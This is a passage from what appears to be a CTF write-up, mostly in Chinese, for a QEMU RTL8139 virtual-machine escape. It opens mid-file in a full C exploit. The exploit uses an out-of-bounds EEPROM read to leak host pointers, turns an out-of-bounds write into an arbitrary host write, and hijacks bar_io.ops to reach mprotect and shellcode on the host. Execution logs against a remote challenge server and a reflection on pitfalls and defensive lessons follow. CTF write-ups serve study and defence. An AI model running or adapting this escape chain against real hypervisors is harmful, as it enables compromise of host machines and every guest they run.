    outl_p(PORT_CF8, 0x80000000u | ((uint32_t)dev << 11) | (off & 0xfc));
    outl_p(PORT_CFC + (off & 3), v);
}

static void setup_pci_and_dma(void)
{
    if (syscall(SYS_iopl, 3) != 0)
        die("iopl(3)");

    int dev = -1;
    for (int d = 0; d < 32; d++) {
        uint32_t id = pci_cfg_read32(d, 0);
        if (id == 0x813910ecU) {
            dev = d;
            break;
        }
    }
    if (dev < 0) die("rtl8139 PCI device not found");
    fprintf(stderr, "[+] rtl8139 at 00:%02x.0\n", dev);

    uint16_t cmd = pci_cfg_read16(dev, 4);
    pci_cfg_write16(dev, 4, (uint16_t)(cmd | 0x0007)); /* IO + MEM + BM */

    uint32_t bar0 = pci_cfg_read32(dev, 0x10);
    pbase = (uint16_t)(bar0 & ~3u);
    fprintf(stderr, "[+] BAR0=0x%08x -> io base 0x%x, cmd=0x%x\n",
            bar0, pbase, pci_cfg_read16(dev, 4));
    if (!pbase) die("invalid BAR0");

    dma_page = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
    if (dma_page == MAP_FAILED) die("mmap dma page");
    memset(dma_page, 0, 0x1000);
    if (mlock(dma_page, 0x1000) != 0) {
        fprintf(stderr, "[!] mlock failed: %s\n", strerror(errno));
    }
    dma_phys = virt_to_phys(dma_page);
    guest_data = dma_page + 0x100;
    fprintf(stderr, "[+] dma_page=%p phys=0x%llx\n", dma_page,
            (unsigned long long)dma_phys);
}

static void eep_cfg(uint8_t v)
{
    outb_p(pbase + R_CFG9346, v);
}

static inline void eep_edge(int bit)
{
    bit &= 1;
    eep_cfg(0x80 | 0x08 | (bit << 1));       /* CS=1, SK=0, DI=bit */
    eep_cfg(0x80 | 0x08 | 0x04 | (bit << 1));/* CS=1, SK=1 -> rising edge */
}

static void eep_start_cmd(uint8_t cmd)
{
    eep_cfg(0x80);          /* CS=0 */
    eep_cfg(0x80 | 0x08);   /* CS=1, SK=0 */
    eep_edge(1);            /* sync 1 -> read_command */
    for (int i = 7; i >= 0; i--)
        eep_edge((cmd >> i) & 1);
}

static uint16_t eep_read_word(void)
{
    uint16_t v = 0;
    for (int i = 0; i < 16; i++) {
        eep_cfg(0x80 | 0x08);       /* SK=0 */
        eep_cfg(0x80 | 0x08 | 0x04);/* SK=1 */
        v = (uint16_t)((v << 1) | (inb_p(pbase + R_CFG9346) & 1));
    }
    return v;
}

static void eep_write_word(uint16_t v)
{
    for (int i = 15; i >= 0; i--)
        eep_edge((v >> i) & 1);
}

static void eep_dump_words(uint16_t *words, int n)
{
    for (int i = 0; i < n; i++)
        words[i] = eep_read_word();
}

static void eep_leak_from63(uint16_t *words, int n)
{
    eep_start_cmd(0x80 | 63);
    eep_dump_words(words, n);
    eep_cfg(0x80); /* CS low */
}

static uint64_t words_to_u64(uint16_t *words, int idx63_offset, int idx, int nwords)
{
    int i = idx - idx63_offset;
    if (i < 0 || i + 3 >= nwords) return 0;
    return (uint64_t)words[i]
         | ((uint64_t)words[i + 1] << 16)
         | ((uint64_t)words[i + 2] << 32)
         | ((uint64_t)words[i + 3] << 48);
}

/* Sequentially write EEPROM indices 63..123 via the OOB write primitive,
 * setting cplus_txbuffer/len/offset at the end. */
static void eep_set_txbuf(uint64_t ptr, uint32_t len, uint32_t off)
{
    eep_start_cmd(0x40 | 63); /* WRITE starting at addr 63 */

    for (int idx = 63; idx <= 123; idx++) {
        uint16_t w = 0;

        if (idx == 64) {
            w = 0x0004;          /* keep eeprom.mode == Chip9346_data_write */
        } else if (idx == 65) {
            w = 0;               /* high half of mode */
        } else if (idx == 71) {
            w = 0x0001;          /* eecs=1, eesk=0 */
        } else if (idx >= 116 && idx <= 119) {
            w = (uint16_t)(ptr >> (16 * (idx - 116)));
        } else if (idx == 120) {
            w = (uint16_t)(len & 0xffff);
        } else if (idx == 121) {
            w = (uint16_t)(len >> 16);
        } else if (idx == 122) {
            w = (uint16_t)(off & 0xffff);
        } else if (idx == 123) {
            w = (uint16_t)(off >> 16);
        } else {
            w = 0;               /* TCTR/TimerInt/tally/padding: benign zeros */
        }
        eep_write_word(w);
    }
    eep_cfg(0x80); /* CS low */
}

static void setup_device(void)
{
    /* Reset chip, then enable Tx/Rx and C+ mode */
    outb_p(pbase + R_CHIPCMD, 0x10); /* CmdReset */
    outb_p(pbase + R_CHIPCMD, 0x0c); /* RxEnb | TxEnb, resets currCPlus*Desc */
    outw_p(pbase + R_CPCMD, 0x0003); /* CPlusRxEnb | CPlusTxEnb */
    outl_p(pbase + R_TXCONFIG, 0x00000000); /* no loopback, normal Tx */

    outl_p(pbase + R_TXADDR0, (uint32_t)(dma_phys & 0xffffffffULL));
    outl_p(pbase + R_TXADDR0 + 4, (uint32_t)(dma_phys >> 32));

    fprintf(stderr, "[+] device reset/configured, tx ring phys=0x%llx\n",
            (unsigned long long)dma_phys);
}

static void issue_tx_ring(uint64_t src_phys, uint32_t size)
{
    struct tx_desc *d = (struct tx_desc *)dma_page;
    d->dw0 = TX_OWN | TX_FS | TX_EOR | (size & 0xffff);
    d->dw1 = 0;
    d->buf_lo = (uint32_t)(src_phys & 0xffffffffULL);
    d->buf_hi = (uint32_t)(src_phys >> 32);
    __sync_synchronize();
    outb_p(pbase + R_TXPOLL, 0x40);
    __sync_synchronize();
}

static void arb_host_write(uint64_t dst, const void *src, uint32_t len)
{
    if (len > 0x800) {
        fprintf(stderr, "[-] arb_host_write too large\n");
        exit(1);
    }
    eep_set_txbuf(dst, 0x7fffffffU, 0);
    memcpy(guest_data, src, len);
    __sync_synchronize();
    issue_tx_ring(dma_phys + 0x100, len);
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    fprintf(stderr, "[*] rtl8139 escape exploit starting\n");

    setup_pci_and_dma();
    setup_device();

    /* 1. Allocate cplus_txbuffer (64KB) without LS so it stays alive. */
    memset(guest_data, 0x41, 32);
    __sync_synchronize();
    issue_tx_ring(dma_phys + 0x100, 32);
    fprintf(stderr, "[+] initial C+ Tx issued (cplus_txbuffer allocated)\n");

    /* 2. OOB EEPROM read: leak PIE base, RTL8139State ptr and cplus_txbuffer. */
    enum { NW = 193 }; /* indices 63..255 */
    static uint16_t words[NW];
    eep_leak_from63(words, NW);

    uint64_t txbuf = words_to_u64(words, 63, 116, NW);
    uint64_t timer = words_to_u64(words, 63, 124, NW);
    uint64_t leak_owner = words_to_u64(words, 63, 164, NW);
    uint64_t leak_ops = words_to_u64(words, 63, 172, NW);
    uint64_t state = words_to_u64(words, 63, 176, NW);

    fprintf(stderr, "[+] leaks: txbuf=0x%llx timer=0x%llx owner=0x%llx\n",
            (unsigned long long)txbuf, (unsigned long long)timer,
            (unsigned long long)leak_owner);
    fprintf(stderr, "[+] leaks: bar_io.ops=0x%llx bar_io.opaque=0x%llx\n",
            (unsigned long long)leak_ops, (unsigned long long)state);

    if (!txbuf || !leak_ops || !state) {
        fprintf(stderr, "[-] bad leaks\n");
        return 1;
    }
    uint64_t pie = leak_ops - OFF_RTL8139_IO_OPS;
    uint64_t mprotect_plt = pie + OFF_MPROTECT_PLT;
    uint64_t sc_addr = (txbuf + 0xfffULL) & ~0xfffULL;
    uint64_t fake_ops_addr = (txbuf + 0x8000ULL) & ~0xfULL;

    fprintf(stderr, "[+] pie=0x%llx mprotect@plt=0x%llx sc_addr=0x%llx fake_ops=0x%llx\n",
            (unsigned long long)pie, (unsigned long long)mprotect_plt,
            (unsigned long long)sc_addr, (unsigned long long)fake_ops_addr);
    if ((pie & 0xfff) != 0) {
        fprintf(stderr, "[-] PIE base not page aligned, aborting\n");
        return 1;
    }

    /* Optional sanity test of the arbitrary host write primitive on tally
     * counter TxOk (EEPROM index 84), then read it back. */
    uint64_t testval = 0x1122334455667788ULL;
    arb_host_write(state + 0x2c20, &testval, 8);
    eep_leak_from63(words, NW);
    uint64_t got = words_to_u64(words, 63, 84, NW);
    fprintf(stderr, "[*] arb-write self-test: wrote 0x%llx read 0x%llx %s\n",
            (unsigned long long)testval, (unsigned long long)got,
            got == testval ? "OK" : "FAIL");
    if (got != testval) {
        fprintf(stderr, "[-] arbitrary host write primitive failed\n");
        return 1;
    }

    /* 3. Write shellcode into page sc_addr inside the leaked tx buffer. */
    arb_host_write(sc_addr, shellcode, shellcode_len);
    fprintf(stderr, "[+] shellcode written to host 0x%llx (%u bytes)\n",
            (unsigned long long)sc_addr, shellcode_len);

    /* 4. Write fake MemoryRegionOps at txbuf+0x8000. */
    uint8_t fake_ops[0x50];
    memset(fake_ops, 0, sizeof(fake_ops));
    *(uint64_t *)(fake_ops + 0x00) = sc_addr;          /* .read  -> shellcode */
    *(uint64_t *)(fake_ops + 0x08) = mprotect_plt;     /* .write -> mprotect@plt */
    *(uint32_t *)(fake_ops + 0x20) = 2;                /* DEVICE_LITTLE_ENDIAN */
    *(uint32_t *)(fake_ops + 0x40) = 1;                /* impl.min_access_size */
    *(uint32_t *)(fake_ops + 0x44) = 4;                /* impl.max_access_size */
    arb_host_write(fake_ops_addr, fake_ops, sizeof(fake_ops));
    fprintf(stderr, "[+] fake MemoryRegionOps written to host 0x%llx\n",
            (unsigned long long)fake_ops_addr);

    /* 5. Overwrite bar_io.ops and bar_io.opaque (s+0x2cd0). */
    uint64_t hook[2];
    hook[0] = fake_ops_addr;
    hook[1] = sc_addr;
    arb_host_write(state + 0x2cd0ULL, hook, sizeof(hook));
    fprintf(stderr, "[+] bar_io.ops/opaque overwritten, triggering mprotect + shellcode\n");

    /* 6. Trigger fake write -> mprotect(sc_addr, 0xf0, RWX). */
    outb_p(pbase + 0xf0, 7);
    /* 7. Trigger fake read -> jump to shellcode at sc_addr. */
    (void)inb_p(pbase + 0x00);

    /* Should never return if shellcode runs. */
    fprintf(stderr, "[-] returned from fake read, exploit failed\n");
    return 1;
}
```

#### Execution Result

```text
$ musl-gcc -static -Os -s -o exp exploit.c
$ gzip -9 -c exp > exp.gz
$ echo 'LOCAL_FLAG{test_flag_1234567890}' > /tmp/host_flag_test_01234567
$ ./run.sh   # 上传并执行 /tmp/exp 后，串口收到本地测试 flag
LOCAL_FLAG{test_flag_1234567890}
LOCAL_FLAG{test_flag_1234567890}
$ ncat --ssl pwn-3b64026bf3.ccb.xctf.org.cn 9999   # 上传并执行 /tmp/exp
flag{l2Zfg3R1tnVeWuPRxnGFOBdNZeFqXtPs}
```

---

## Reflection

本题的难点不在于绕过现代 ELF 缓解，而在于先在看似“版本对得上公开 CVE”的 QEMU 二进制里排除干扰项，再定位出题人藏在设备状态机中的自定义越界原语，并把 EEPROM 越界读写逐步升级为任意宿主写和控制流劫持。

关键经验与踩坑：

1. **不要被 CVE-2026-128868 带偏**：版本和 RTL8139 都对得上，但本题是 `pc-i440fx-11.1` 拓扑，没有 PCIe root port / MMCONFIG，ACPI hotplug 又在 I/O 空间，公开 DMA 重入路径不可用；题目实际漏洞是 EEPROM 状态机缺少 `& 0x3f`。
2. **二进制 diff 是定位自定义补丁的高效方法**：用同版本 GCC 和上游 QEMU v11.1.1 重编译后对比函数大小，只有 `rtl8139_io_writeb` 增大 `0x23` 字节，立即把范围收敛到内联的 C+ TX 与 EEPROM 状态机。
3. **EEPROM 越界写必须保持状态字段**：
   - idx 64 写 `0x0004`，否则 `mode` 被破坏，无法继续写；
   - idx 71 写 `0x0001`，保持 `eecs=1, eesk=0`，否则后续 `Cfg9346` 写会重置状态机；
   - 其余状态字段填 0 即可。
4. **C+ TX 任意写时不要设置 `TX_LS`**：设置 LS 会进入 `rtl8139_transfer_frame`，可能触发额外发送/释放逻辑；仅设置 `OWN|FS|EOR` 可以让函数在 `pci_dma_read` 写入宿主地址后直接返回，同时保留 `cplus_txbuffer` 指针。
5. **`bar_io.ops` 与 `bar_io.opaque` 是连续的 16 字节**，可以用一次任意写同时覆盖，伪造的 `MemoryRegionOps` 中 `.write` 指向 `mprotect@plt`、`.read` 指向 shellcode 页，再用两次 guest 端口 I/O 完成“先改权限、再跳转”。
6. **不需要 libc 基址**：利用 `mprotect@plt` 加堆页内 shellcode 完成最终代码执行，只需要 PIE 基址和 `cplus_txbuffer` 堆地址，二者都来自同一次 EEPROM OOB 泄漏。
7. **远程回传使用多 fd 写**：不同部署方式下 QEMU 串口可能走 stdio、pty 或 TCP socket，shellcode 遍历低 fd 并设置 `O_NONBLOCK` 后写入，可稳定把 flag 送回当前连接。
8. **防御启示**：设备状态机对数组索引必须做边界约束，不能依赖调用方或命令字段隐含范围；QEMU 设备模型中也应避免让单一可配置字段同时决定访问地址与自动递增，外部输入触发的 DMA 目标应经过 memory region 权限校验。
